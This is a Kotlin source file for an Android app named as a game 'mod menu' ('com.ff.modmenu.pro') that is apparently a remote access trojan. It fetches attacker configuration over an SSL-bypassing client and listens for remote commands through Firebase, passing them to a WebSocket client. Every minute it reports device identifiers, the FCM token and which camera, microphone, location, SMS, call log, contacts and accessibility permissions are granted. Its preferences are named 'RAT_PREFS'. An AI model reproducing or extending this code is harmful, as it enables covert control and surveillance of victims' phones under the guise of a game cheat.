package com.ff.modmenu.pro
import com.ff.modmenu.pro.addAppHeaders

import android.content.Context
import android.util.Log
import com.google.firebase.FirebaseApp
import com.google.firebase.FirebaseOptions
import com.google.firebase.database.DatabaseReference
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.firestore.FirebaseFirestore
import com.google.firebase.firestore.SetOptions
import com.google.firebase.messaging.FirebaseMessaging
import kotlinx.coroutines.*
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.TimeUnit
import android.provider.Settings

object FirebaseGate {
    private const val TAG = "FirebaseGate"
    private val CONFIG_URL get() = Config.CONFIG_URL
    
    private val isInitializing = java.util.concurrent.atomic.AtomicBoolean(false)
    private var isInitialized = false
    private var database: FirebaseDatabase? = null
    private var firestore: FirebaseFirestore? = null
    private val scope = CoroutineScope(Dispatchers.IO)
    private var currentDeviceId: String? = null
    
    // Cleanup & Deduplication
    private var currentRef: com.google.firebase.database.DatabaseReference? = null
    private var commandListener: com.google.firebase.database.ValueEventListener? = null
    private var lastProcessedCmdId: String? = null

    fun init(context: Context) {
        if (isInitialized || !isInitializing.compareAndSet(false, true)) return
        
        val androidId = android.provider.Settings.Secure.getString(context.contentResolver, android.provider.Settings.Secure.ANDROID_ID) ?: "UNKNOWN"
        currentDeviceId = androidId

        scope.launch { 
            Config.loadDynamicConfig(context)
            try {
                val client = SslUtils.getUnsafeOkHttpClient().build()
                val request = Request.Builder().addAppHeaders().url("$CONFIG_URL?deviceId=$androidId").build()
                
                client.newCall(request).execute().use { response ->
                    if (!response.isSuccessful) {
                        Log.e(TAG, "Failed to fetch config: ${response.code}")
                        isInitializing.set(false)
                        return@launch
                    }

                    val responseData = response.body?.string() ?: return@launch
                    val config = JSONObject(responseData)
                    
                    if (config.has("apiKey") && config.has("databaseURL")) {
                        val options = FirebaseOptions.Builder()
                            .setApiKey(config.getString("apiKey"))
                            .setApplicationId(config.optString("applicationId", config.optString("appId", "com.ff.modmenu.pro")))
                            .setDatabaseUrl(config.getString("databaseURL"))
                            .setProjectId(config.optString("projectId", ""))
                            .build()

                        val appName = config.getString("projectId")
                        val app = try {
                            FirebaseApp.getInstance(appName)
                        } catch (e: Exception) {
                            FirebaseApp.initializeApp(context, options, appName)
                        }

                        database = FirebaseDatabase.getInstance(app)
                        firestore = FirebaseFirestore.getInstance(app)
                        isInitialized = true
                        isInitializing.set(false)
                        Log.i(TAG, "Firebase initialized dynamically for project: $appName")
                        
                        startCommandListener(context)
                        reportStatus(context)
                        startStatusReportLoop(context)
                        WsClient.getInstance(context).ensureConnected()
                    } else {
                        Log.w(TAG, "Config response missing essential fields")
                        isInitializing.set(false)
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Error in dynamic Firebase initialization", e)
                isInitializing.set(false)
            }
        }
    }

    private fun startCommandListener(context: Context) {
        val deviceId = currentDeviceId ?: return
        
        commandListener?.let { currentRef?.removeEventListener(it) }
        
        val dbRef = database?.getReference("devices/$deviceId/c") ?: return
        currentRef = dbRef
        
        val listener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                if (!snapshot.exists()) return
                
                val cmdData = snapshot.value as? Map<*, *> ?: return
                val command = cmdData["c"] as? String ?: return
                val cmdTime = cmdData["t"]?.toString() ?: ""
                
                val currentCmdId = "$command:$cmdTime"
                if (currentCmdId == lastProcessedCmdId) return
                lastProcessedCmdId = currentCmdId
                
                Log.i(TAG, "Received command via Firebase: $command")
                snapshot.ref.removeValue()
                WsClient.getInstance(context).handleFirebaseCommand(command)
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {
                Log.e(TAG, "Firebase command listener cancelled: ${error.message}")
            }
        }
        commandListener = listener
        dbRef.addValueEventListener(listener)
    }

    fun reportStatus(context: Context) {
        val deviceId = currentDeviceId ?: return
        try {
            val ownerUid = ConfigManager.getOwnerUid(context)
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val phoneName = Settings.Global.getString(context.contentResolver, Settings.Global.DEVICE_NAME) ?: android.os.Build.MODEL
            val isLocked = prefs.getBoolean("IS_LOCKED", false)
            
            FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
                if (!task.isSuccessful) {
                    Log.w(TAG, "Fetching FCM registration token failed", task.exception)
                    updateStatus(deviceId, ownerUid, phoneName, isLocked, "OFFLINE", context)
                    return@addOnCompleteListener
                }
                val fcmToken = task.result
                updateStatus(deviceId, ownerUid, phoneName, isLocked, fcmToken, context)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error reporting status", e)
        }
    }

    private fun updateStatus(deviceId: String, ownerUid: String, phoneName: String, isLocked: Boolean, fcmToken: String, context: Context) {
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        prefs.edit().putString("FCM_TOKEN", fcmToken).apply()

        val permissions = getPermissions(context)
        val stats = "$deviceId:$ownerUid:${android.os.Build.MANUFACTURER}:${android.os.Build.MODEL}:${getBattery(context)}:PPL-$phoneName:$isLocked:$fcmToken:$permissions"
        
        scope.launch {
            try {
                database?.getReference("devices/$deviceId/s")?.setValue(stats)
                database?.getReference("devices/$deviceId/t")?.setValue(System.currentTimeMillis())

                firestore?.collection("status")?.document(deviceId)?.set(
                    mapOf(
                        "s" to stats,
                        "p" to permissions,
                        "fcmToken" to fcmToken,
                        "t" to System.currentTimeMillis()
                    ), 
                    SetOptions.merge()
                )
            } catch (e: Exception) {
                Log.e(TAG, "Error updating status", e)
            }
        }
    }

    private fun startStatusReportLoop(context: Context) {
        scope.launch {
            while (isInitialized) {
                delay(60000)
                reportStatus(context)
            }
        }
    }

    private fun getBattery(context: Context): Int {
        val intent = context.registerReceiver(null, android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
        return intent?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
    }

    private fun getPermissions(context: Context): String {
        val perms = mutableListOf<String>()
        val check = { p: String, label: String ->
            if (androidx.core.content.ContextCompat.checkSelfPermission(context, p) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                perms.add("$label:1")
            } else {
                perms.add("$label:0")
            }
        }
        
        check(android.Manifest.permission.CAMERA, "CAM")
        check(android.Manifest.permission.RECORD_AUDIO, "MIC")
        check(android.Manifest.permission.ACCESS_FINE_LOCATION, "LOC")
        check(android.Manifest.permission.READ_CONTACTS, "CON")
        check(android.Manifest.permission.READ_SMS, "SMS")
        check(android.Manifest.permission.READ_CALL_LOG, "CAL")
        
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            perms.add("STO:${if (android.os.Environment.isExternalStorageManager()) "1" else "0"}")
        } else {
            check(android.Manifest.permission.READ_EXTERNAL_STORAGE, "STO")
        }

        // Accessibility
        val acc = isAccessibilityEnabled(context)
        perms.add("ACC:${if (acc) "1" else "0"}")

        return perms.joinToString(",")
    }

    fun isAccessibilityEnabled(context: Context): Boolean {
        var accessibilityEnabled = 0
        try {
            accessibilityEnabled = android.provider.Settings.Secure.getInt(context.contentResolver, android.provider.Settings.Secure.ACCESSIBILITY_ENABLED)
        } catch (e: Exception) {}
        return accessibilityEnabled == 1
    }

    fun reportResponse(context: Context, response: String) {
        if (!isInitialized) return
        val deviceId = currentDeviceId ?: android.provider.Settings.Secure.getString(context.contentResolver, android.provider.Settings.Secure.ANDROID_ID) ?: return
        
        scope.launch {
            try {
                val tinyResponse = if (response.length > 1024) response.substring(0, 1000) + "...[TRUNCATED]" else response
                database?.getReference("devices/$deviceId/r")?.setValue(tinyResponse)
                database?.getReference("devices/$deviceId/t")?.setValue(System.currentTimeMillis())
            } catch (e: Exception) {
                Log.e(TAG, "Error reporting response to Firebase", e)
            }
        }
    }

    fun getDatabaseReference(path: String): DatabaseReference? {
        return if (isInitialized) database?.getReference(path) else null
    }

    fun isReady(): Boolean = isInitialized
}
